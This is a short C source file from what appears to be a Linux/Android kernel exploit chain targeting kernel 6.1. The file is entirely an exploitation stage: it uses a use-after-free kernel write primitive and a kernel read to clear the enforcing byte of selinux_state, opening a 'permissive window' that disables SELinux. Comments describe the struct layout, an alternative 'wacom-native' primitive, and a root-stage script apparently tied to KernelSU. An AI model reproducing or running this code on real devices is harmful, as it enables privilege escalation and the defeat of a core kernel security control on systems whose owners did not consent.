/*
 * SELinux permissive window.
 *
 * On 6.1 selinux_state is:
 *   +0 enforcing (bool), +1 checkreqprot, +2 initialized, +3.. policycap[].
 * The UAF write is an exact 8-byte write, so write the current first word
 * with only the low byte cleared: enforcing=0 while checkreqprot,
 * initialized=1 and policycap[] stay untouched.  (wacom-native uses a zero
 * word ending on enforcing for its fixed-value primitive; the exact write
 * does not need to touch the 7 bytes before the struct.)
 *
 * Enforcing is restored by the uid-0 stage script after ksud late-load; the
 * parent only reads /sys/fs/selinux/enforce afterwards.
 */
#include "histogram.h"

int selinux_window_store(unsigned long long slide)
{
    unsigned long long state = SYM_SELINUX_STATE + slide;
    unsigned long long cur = 0, val;

    if (!is_writable(state, slide)) {
        wlog("[!] selinux: %#llx outside .data/.bss\n", state);
        return -1;
    }
    if (kread64(state, &cur) != 0) {
        wlog("[!] selinux: cannot read selinux_state\n");
        return -1;
    }
    if ((cur & 0xff) == 0) {
        wlog("[hist] selinux: already permissive (state=%#llx)\n", cur);
        return 0;
    }
    val = cur & ~0xffULL;
    wlog("[hist] selinux: state=%#llx -> %#llx\n", cur, val);
    if (hist_write8(state, val, "selinux", VERIFY_LOW_BYTE) != 0)
        return -1;
    wlog("[+] selinux: permissive window open at %#llx\n", state);
    return 0;
}
